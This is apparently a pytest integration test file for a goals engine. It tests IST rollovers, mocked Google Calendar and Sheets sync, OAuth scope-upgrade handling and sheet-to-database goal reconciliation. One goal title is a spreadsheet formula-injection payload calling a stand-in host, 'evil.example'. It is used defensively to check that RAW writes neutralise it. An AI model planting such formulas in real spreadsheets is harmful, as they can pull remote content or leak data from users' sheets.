"""Integration tests for Goals Engine, IST rollovers, Calendar/Sheets sync, and Upgrade Scopes."""

from __future__ import annotations

import json
from datetime import UTC, date, datetime, timedelta
from urllib.parse import parse_qs, urlparse

import httpx
import respx

from oas.config import Settings
from oas.container import ServiceContainer, build_container
from oas.db.models import utcnow
from oas.domain.enums import (
    ANALYTICS_READONLY_SCOPE,
    CALENDAR_READONLY_SCOPE,
    CALENDAR_SCOPE,
    DRIVE_READONLY_SCOPE,
    GMAIL_READONLY_SCOPE,
    GOOGLE_ADS_SCOPE,
    INDEXING_SCOPE,
    ROLE_SCOPE_PRESETS,
    SHEETS_READONLY_SCOPE,
    SHEETS_SCOPE,
    WEBMASTERS_READONLY_SCOPE,
    AccountRole,
    AccountStatus,
    GoalCadence,
    GoalType,
    WorkspaceBindingType,
)
from oas.infra.gmail_client import CALENDAR_API_BASE, GOOGLE_TOKEN_URL, SHEETS_API_BASE
from oas.services.workspace_service import GOOGLE_USERINFO_URL


async def test_goals_lag_safe_evaluation_ist_rollover_and_calendar_sheets_sync(
    migrated_settings: Settings,
) -> None:
    cfg = migrated_settings.model_copy(
        update={
            "google_calendar_id": "cal-growth-os",
            "google_sheet_id": "sheet-growth-os",
            "goal_timezone": "Asia/Kolkata",
        }
    )
    c = build_container(cfg)
    try:
        # Connect active workspace_ops account
        acct = await c.workspaces.create_oauth_account(
            label="ops-sync",
            email_address="ops@toolbox24.org",
            from_name="Ashanul Ops",
            account_role=AccountRole.WORKSPACE_OPS,
            actor_id="owner",
            actor_scope="dashboard:write",
            correlation_id="goals-1",
        )
        ops_id = int(acct["id"])
        enc = c.vault.encrypt_json(
            {
                "client_id": "cid",
                "client_secret": "csec",
                "access_token": "tok-ops",
                "refresh_token": "rtok-ops",
            }
        )
        async with c.uow_factory() as uow:
            await uow.workspaces.update_fields(
                ops_id,
                encrypted_creds=enc,
                token_expires_at=utcnow() + timedelta(hours=1),
                status=AccountStatus.ACTIVE.value,
            )
            # Seed lagged GSC data (2 days behind) + GA4 data
            await uow.analytics.upsert_daily_metric(
                metric_date=date(2026, 12, 6),
                source="gsc",
                clicks=42,
                impressions=800,
                ctr=0.0525,
                avg_position=7.1,
                indexed_pages=510,
            )
            await uow.analytics.upsert_daily_metric(
                metric_date=date(2026, 12, 8),
                source="ga4",
                sessions=95,
                engaged_sessions=70,
                active_users=80,
                conversions=3,
            )

        # Create recurring daily goal for Dec 7 IST (period_end ahead of Dec 6 max_gsc_date)
        g_daily = await c.goals.create_goal(
            title="Daily GSC Clicks",
            cadence=GoalCadence.DAILY,
            goal_type=GoalType.AUTOMATED_METRIC,
            metric_key="gsc.clicks_daily",
            target_value=30.0,
            unit="clicks",
            is_recurring=True,
            period_start=date(2026, 12, 7),
            period_end=date(2026, 12, 7),
        )
        # gsc.clicks_daily resolved cleanly from max_gsc_date (Dec 6 => 42 >= 30 -> achieved!)
        assert g_daily["current_value"] == 42.0
        assert g_daily["status"] == "achieved"

        # Create recurring active daily goal for Dec 7 that will miss & rollover on Dec 8 IST
        g_missed = await c.goals.create_goal(
            title="Daily Manual Outreach Target",
            cadence=GoalCadence.DAILY,
            goal_type=GoalType.MANUAL,
            target_value=5.0,
            current_value=2.0,
            unit="count",
            is_recurring=True,
            period_start=date(2026, 12, 7),
            period_end=date(2026, 12, 7),
        )
        assert g_missed["status"] == "active"

        # Evaluate at 2026-12-08 02:00 IST (= 2026-12-07 20:30 UTC)
        eval_res = await c.goals.evaluate_and_rollover(
            now_utc=datetime(2026, 12, 7, 20, 30, tzinfo=UTC)
        )
        assert eval_res["today_local"] == "2026-12-08"
        assert eval_res["missed"] == 1
        assert len(eval_res["rolled_over"]) == 1
        rolled = eval_res["rolled_over"][0]
        assert rolled["period_start"] == date(2026, 12, 8)
        assert rolled["status"] == "active"

        # Repeat evaluation must be idempotent (no duplicate rolled-over goal)
        eval_res_2 = await c.goals.evaluate_and_rollover(
            now_utc=datetime(2026, 12, 7, 20, 35, tzinfo=UTC)
        )
        assert len(eval_res_2["rolled_over"]) == 0

        # Bind Calendar & Sheet and verify idempotent Calendar upsert + Sheets RAW sync
        await c.workspace_sync.upsert_binding(
            binding_type=WorkspaceBindingType.CALENDAR_GOALS,
            workspace_account_id=ops_id,
            external_id="cal-growth-os",
            actor_id="owner",
            actor_scope="dashboard:write",
            correlation_id="bind-1",
        )
        await c.workspace_sync.upsert_binding(
            binding_type=WorkspaceBindingType.SHEET_MASTER,
            workspace_account_id=ops_id,
            external_id="sheet-growth-os",
            actor_id="owner",
            actor_scope="dashboard:write",
            correlation_id="bind-2",
        )

        # Include formula-like title on a goal to verify RAW write option protects Sheets
        g_formula = await c.goals.create_goal(
            title="=IMPORTXML('http://evil.example', '//a')",
            cadence=GoalCadence.WEEKLY,
            goal_type=GoalType.MANUAL,
            target_value=1.0,
        )

        captured_sheet_body: dict[str, object] = {}
        captured_cal_creates: list[dict[str, object]] = []

        def _cal_events_get(request: httpx.Request) -> httpx.Response:
            return httpx.Response(200, json={"items": []})

        def _cal_events_post(request: httpx.Request) -> httpx.Response:
            payload = json.loads(request.content.decode("utf-8"))
            captured_cal_creates.append(payload)
            oid = payload["extendedProperties"]["private"]["oas_goal_id"]
            return httpx.Response(200, json={"id": f"gcal-ev-{oid}"})

        def _sheet_batch_update(request: httpx.Request) -> httpx.Response:
            captured_sheet_body.update(json.loads(request.content.decode("utf-8")))
            return httpx.Response(200, json={"totalUpdatedRows": 10})

        with respx.mock(assert_all_called=True) as router:
            router.get(f"{CALENDAR_API_BASE}/calendars/cal-growth-os/events").mock(
                side_effect=_cal_events_get
            )
            router.post(f"{CALENDAR_API_BASE}/calendars/cal-growth-os/events").mock(
                side_effect=_cal_events_post
            )
            router.get(f"{SHEETS_API_BASE}/spreadsheets/sheet-growth-os").mock(
                return_value=httpx.Response(
                    200,
                    json={"sheets": [{"properties": {"title": "Daily_KPIs"}}]},
                )
            )
            add_tab_route = router.post(
                f"{SHEETS_API_BASE}/spreadsheets/sheet-growth-os:batchUpdate"
            ).mock(return_value=httpx.Response(200, json={}))
            router.post(
                f"{SHEETS_API_BASE}/spreadsheets/sheet-growth-os/values:batchClear"
            ).mock(return_value=httpx.Response(200, json={}))
            router.post(
                f"{SHEETS_API_BASE}/spreadsheets/sheet-growth-os/values:batchUpdate"
            ).mock(side_effect=_sheet_batch_update)

            sync_out = await c.workspace_sync.sync_ops(calendar=True, sheets=True)
            assert sync_out["calendar"]["events_upserted"] >= 3
            assert add_tab_route.call_count == 1
            assert set(sync_out["sheets"]["tabs_created"]) == {
                "Goals_Board",
                "Bug_Reports",
                "Codebase_PRs",
            }
            assert captured_sheet_body["valueInputOption"] == "RAW"
            # Verify exclusive end.date (+1 day) and extendedProperties
            sample_ev = captured_cal_creates[0]
            assert sample_ev["end"]["date"] > sample_ev["start"]["date"]

        # Repeat Calendar sync uses PATCH via saved calendar_event_id (zero duplicate POSTs)
        with respx.mock(assert_all_called=True) as router:
            patch_routes = [
                router.patch(
                    f"{CALENDAR_API_BASE}/calendars/cal-growth-os/events/gcal-ev-{gid}"
                ).mock(return_value=httpx.Response(200, json={"id": f"gcal-ev-{gid}"}))
                for gid in (g_daily["id"], g_missed["id"], rolled["id"], g_formula["id"])
            ]
            await c.workspace_sync.sync_ops(
                calendar=True,
                sheets=False,
                force=True,
                actor_scope="dashboard:write",
            )
            assert all(r.call_count == 1 for r in patch_routes)

        # Deleting a goal best-effort deletes its Calendar event too
        with respx.mock(assert_all_called=True) as router:
            del_route = router.delete(
                f"{CALENDAR_API_BASE}/calendars/cal-growth-os/events/gcal-ev-{g_formula['id']}"
            ).mock(return_value=httpx.Response(204))
            del_res = await c.goals.delete_goal(
                int(g_formula["id"]),
                actor_id="owner",
                actor_scope="dashboard:write",
                correlation_id="del-goal",
            )
            assert del_res["deleted"] is True
            assert del_res["calendar_event_deleted"] is True
            assert del_route.call_count == 1
    finally:
        await c.close()


async def test_scope_upgrade_flow_and_granular_oauth_consent_accuracy(
    container: ServiceContainer,
) -> None:
    # Create an outreach account and confirm it NEVER gets Analytics/Sheets/Calendar scopes
    outreach_acct = await container.workspaces.create_oauth_account(
        label="outreach-isolated",
        email_address="sender@toolbox24.org",
        from_name="Sender",
        account_role=AccountRole.OUTREACH,
        actor_id="owner",
        actor_scope="dashboard:write",
        correlation_id="iso-1",
    )
    assert outreach_acct["missing_scopes"] == []

    # Simulate pre-v2.1 workspace_ops account holding only legacy 4 readonly scopes
    ops_acct = await container.workspaces.create_oauth_account(
        label="legacy-ops",
        email_address="legacy-ops@toolbox24.org",
        from_name="Ops",
        account_role=AccountRole.WORKSPACE_OPS,
        actor_id="owner",
        actor_scope="dashboard:write",
        correlation_id="upg-1",
    )
    ops_id = int(ops_acct["id"])
    old_scopes = [
        GMAIL_READONLY_SCOPE,
        DRIVE_READONLY_SCOPE,
        CALENDAR_READONLY_SCOPE,
        SHEETS_READONLY_SCOPE,
    ]
    enc = container.vault.encrypt_json(
        {
            "client_id": "cid",
            "client_secret": "csec",
            "access_token": "old-tok",
            "refresh_token": "existing-refresh-token",
        }
    )
    async with container.uow_factory() as uow:
        await uow.workspaces.update_fields(
            ops_id,
            scopes_json=json.dumps(old_scopes),
            encrypted_creds=enc,
            status=AccountStatus.ACTIVE.value,
        )

    fetched = await container.workspaces.get_account(ops_id)
    assert fetched["needs_scope_upgrade"] is True
    assert set(fetched["missing_scopes"]) == {
        CALENDAR_SCOPE,
        SHEETS_SCOPE,
        ANALYTICS_READONLY_SCOPE,
        WEBMASTERS_READONLY_SCOPE,
        GOOGLE_ADS_SCOPE,
        INDEXING_SCOPE,
    }

    # Authorize URL requests ALL new preset scopes
    auth_url = await container.workspaces.build_oauth_authorize_url(ops_id, actor_id="owner")
    qs = parse_qs(urlparse(auth_url).query)
    requested_scopes = set(qs["scope"][0].split())
    assert set(ROLE_SCOPE_PRESETS[AccountRole.WORKSPACE_OPS]).issubset(requested_scopes)

    # Simulate user unchecking `spreadsheets` on Google's granular OAuth screen
    partial_granted = " ".join(
        [
            GMAIL_READONLY_SCOPE,
            DRIVE_READONLY_SCOPE,
            CALENDAR_SCOPE,
            ANALYTICS_READONLY_SCOPE,
            WEBMASTERS_READONLY_SCOPE,
            GOOGLE_ADS_SCOPE,
            INDEXING_SCOPE,
        ]
    )
    with respx.mock(assert_all_called=True) as router:
        router.post(GOOGLE_TOKEN_URL).mock(
            return_value=httpx.Response(
                200,
                json={
                    "access_token": "upgraded-tok",
                    "expires_in": 3600,
                    "scope": partial_granted,
                },
            )
        )
        router.get(GOOGLE_USERINFO_URL).mock(
            return_value=httpx.Response(200, json={"email": "legacy-ops@toolbox24.org"})
        )
        completed = await container.workspaces.complete_oauth_callback(
            code="code-upg",
            state=qs["state"][0],
            correlation_id="upg-2",
        )

    # Actual returned scopes persisted truthfully; spreadsheets remains in missing_scopes,
    # and prior refresh_token is preserved cleanly!
    assert completed["missing_scopes"] == [SHEETS_SCOPE]
    assert completed["needs_scope_upgrade"] is True
    async with container.uow_factory() as uow:
        row = await uow.workspaces.get_by_id(ops_id)
        assert row is not None
        assert container.vault.decrypt_json(row.encrypted_creds)["refresh_token"] == "existing-refresh-token"


async def test_create_new_calendar_and_spreadsheet_via_api(
    container: ServiceContainer,
) -> None:
    acct = await container.workspaces.create_oauth_account(
        label="ops-create",
        email_address="ops-create@toolbox24.org",
        from_name="Ashanul",
        account_role=AccountRole.WORKSPACE_OPS,
        actor_id="owner",
        actor_scope="dashboard:write",
        correlation_id="cre-1",
    )
    ops_id = int(acct["id"])
    enc = container.vault.encrypt_json(
        {
            "client_id": "cid",
            "client_secret": "csec",
            "access_token": "tok-cre",
            "refresh_token": "rtok-cre",
        }
    )
    async with container.uow_factory() as uow:
        await uow.workspaces.update_fields(
            ops_id,
            encrypted_creds=enc,
            token_expires_at=utcnow() + timedelta(hours=1),
            status=AccountStatus.ACTIVE.value,
        )

    with respx.mock(assert_all_called=True) as router:
        router.post(f"{CALENDAR_API_BASE}/calendars").mock(
            return_value=httpx.Response(
                200,
                json={"id": "new-cal-123@group.calendar.google.com", "summary": "Growth Goals", "timeZone": "UTC"},
            )
        )
        cal_out = await container.workspace_sync.create_calendar(
            summary="Growth Goals",
            account_id=ops_id,
            bind=True,
            actor_id="owner",
            actor_scope="dashboard:write",
            correlation_id="cre-cal",
        )
        assert cal_out["calendar"]["id"] == "new-cal-123@group.calendar.google.com"
        assert cal_out["binding"] is not None
        assert cal_out["binding"]["external_id"] == "new-cal-123@group.calendar.google.com"

        router.post(f"{SHEETS_API_BASE}/spreadsheets").mock(
            return_value=httpx.Response(
                200,
                json={
                    "spreadsheetId": "new-sheet-999",
                    "spreadsheetUrl": "https://docs.google.com/spreadsheets/d/new-sheet-999/edit",
                    "properties": {"title": "Growth Master"},
                },
            )
        )
        router.get(f"{SHEETS_API_BASE}/spreadsheets/new-sheet-999").mock(
            return_value=httpx.Response(
                200,
                json={
                    "sheets": [
                        {"properties": {"title": t}}
                        for t in ("Daily_KPIs", "Goals_Board", "Bug_Reports", "Codebase_PRs")
                    ]
                },
            )
        )
        router.post(f"{SHEETS_API_BASE}/spreadsheets/new-sheet-999/values:batchClear").mock(
            return_value=httpx.Response(200, json={})
        )
        router.post(f"{SHEETS_API_BASE}/spreadsheets/new-sheet-999/values:batchUpdate").mock(
            return_value=httpx.Response(200, json={"totalUpdatedRows": 4})
        )

        sheet_out = await container.workspace_sync.create_spreadsheet(
            title="Growth Master",
            account_id=ops_id,
            bind=True,
            sync_immediately=True,
            actor_id="owner",
            actor_scope="dashboard:write",
            correlation_id="cre-sheet",
        )
        assert sheet_out["spreadsheet"]["id"] == "new-sheet-999"
        assert sheet_out["binding"]["external_id"] == "new-sheet-999"
        assert sheet_out["sync"]["sheets"]["tabs_updated"] == [
            "Daily_KPIs",
            "Goals_Board",
            "Bug_Reports",
            "Codebase_PRs",
        ]


async def test_multi_property_bindings_and_bidirectional_goals_reconciliation(
    container: ServiceContainer,
) -> None:
    acct = await container.workspaces.create_oauth_account(
        label="ops-multi",
        email_address="ops-multi@toolbox24.org",
        from_name="Ops Multi",
        account_role=AccountRole.WORKSPACE_OPS,
        actor_id="owner",
        actor_scope="dashboard:write",
        correlation_id="multi-1",
    )
    ops_id = int(acct["id"])
    creds = container.vault.encrypt_json(
        {
            "client_id": container.settings.google_oauth_client_id,
            "client_secret": container.settings.google_oauth_client_secret.get_secret_value(),
            "access_token": "ops-tok",
            "refresh_token": "ops-rtok",
        }
    )
    async with container.uow_factory() as uow:
        await uow.workspaces.update_fields(
            ops_id,
            encrypted_creds=creds,
            token_expires_at=utcnow() + timedelta(hours=1),
            scopes_json=json.dumps([SHEETS_SCOPE, WEBMASTERS_READONLY_SCOPE, ANALYTICS_READONLY_SCOPE]),
            status=AccountStatus.ACTIVE.value,
        )

    # Save two GSC properties scoped by (binding_type, property_key)
    b1 = await container.workspace_sync.upsert_binding(
        binding_type=WorkspaceBindingType.GSC_SITE,
        workspace_account_id=ops_id,
        external_id="sc-domain:toolbox24.org",
        property_key="toolbox24",
        is_primary=True,
        actor_id="owner",
        actor_scope="dashboard:write",
        correlation_id="bind-gsc-1",
    )
    b2 = await container.workspace_sync.upsert_binding(
        binding_type=WorkspaceBindingType.GSC_SITE,
        workspace_account_id=ops_id,
        external_id="sc-domain:docs.toolbox24.org",
        property_key="docs",
        is_primary=False,
        actor_id="owner",
        actor_scope="dashboard:write",
        correlation_id="bind-gsc-2",
    )
    assert b1["id"] != b2["id"]
    status_res = await container.workspace_sync.get_sync_status()
    gsc_bindings = [b for b in status_res["bindings"] if b["binding_type"] == "gsc_site"]
    assert len(gsc_bindings) == 2

    # Create 3 goals: open non-conflict, conflict (concurrent DB edit), and finalized (achieved)
    g_open = await container.goals.create_goal(
        title="Publish 5 calculators",
        cadence=GoalCadence.WEEKLY,
        goal_type=GoalType.MANUAL,
        target_value=5.0,
    )
    g_conflict = await container.goals.create_goal(
        title="Ship schema updates",
        cadence=GoalCadence.WEEKLY,
        goal_type=GoalType.MANUAL,
        target_value=10.0,
    )
    g_final = await container.goals.create_goal(
        title="Completed milestone",
        cadence=GoalCadence.MILESTONE,
        goal_type=GoalType.MANUAL,
        target_value=1.0,
    )
    await container.goals.update_goal(
        int(g_final["id"]),
        {"status": "achieved"},
        actor_id="owner",
        actor_scope="dashboard:write",
        correlation_id="fin-final-1",
    )

    # Bind Master Sheet with prior sync snapshot so 3-way conflict check detects DB change vs snapshot
    await container.workspace_sync.upsert_binding(
        binding_type=WorkspaceBindingType.SHEET_MASTER,
        workspace_account_id=ops_id,
        external_id="sheet-bidi-1",
        property_key="default",
        is_primary=True,
        config={
            "tabs": {"goals_board": "Goals_Board"},
            "goals_board_snapshot": {
                str(g_open["id"]): {"target_value": 5.0, "status": "active"},
                str(g_conflict["id"]): {"target_value": 4.0, "status": "active"},  # DB moved 4 -> 10!
                str(g_final["id"]): {"target_value": 1.0, "status": "achieved"},
            },
        },
        actor_id="owner",
        actor_scope="dashboard:write",
        correlation_id="bind-sheet-bidi",
    )

    # Return sheet rows with re-ordered dynamic columns (Status, Title, ID, Target)
    sheet_rows = [
        ["Status", "Title", "ID", "Target"],
        ["paused", "Publish 5 calculators", str(g_open["id"]), "8"],
        ["active", "Ship schema updates", str(g_conflict["id"]), "15"],
        ["active", "Completed milestone", str(g_final["id"]), "99"],
    ]
    with respx.mock(assert_all_called=True) as router:
        router.get(f"{SHEETS_API_BASE}/spreadsheets/sheet-bidi-1/values/Goals_Board!A1:J500").mock(
            return_value=httpx.Response(200, json={"values": sheet_rows})
        )
        rec = await container.workspace_sync.reconcile_goals_from_sheet(
            actor_id="owner",
            actor_scope="dashboard:write",
            correlation_id="reconcile-1",
        )

    assert len(rec["reconciled"]) == 1
    assert rec["reconciled"][0]["goal_id"] == g_open["id"]
    assert len(rec["conflicts"]) == 1
    assert rec["conflicts"][0]["goal_id"] == g_conflict["id"]
    assert rec["skipped_finalized"] == 1

    # Verify DB state: g_open updated, g_conflict retained DB wins, g_final untouched
    async with container.uow_factory() as uow:
        open_db = await uow.goals.get_by_id(int(g_open["id"]))
        conf_db = await uow.goals.get_by_id(int(g_conflict["id"]))
        final_db = await uow.goals.get_by_id(int(g_final["id"]))
        audits, _ = await uow.audit.list_recent(limit=20)
    assert open_db is not None and open_db["target_value"] == 8.0 and open_db["status"] == "paused"
    assert conf_db is not None and conf_db["target_value"] == 10.0  # DB wins
    assert final_db is not None and final_db["status"] == "achieved" and final_db["target_value"] == 1.0
    assert any(a["action"] == "workspace_sync.goals_conflict" for a in audits)

    # Delete second binding cleanly
    del_b = await container.workspace_sync.delete_binding(
        int(b2["id"]), actor_id="owner", actor_scope="dashboard:write", correlation_id="del-b2"
    )
    assert del_b["deleted"] is True
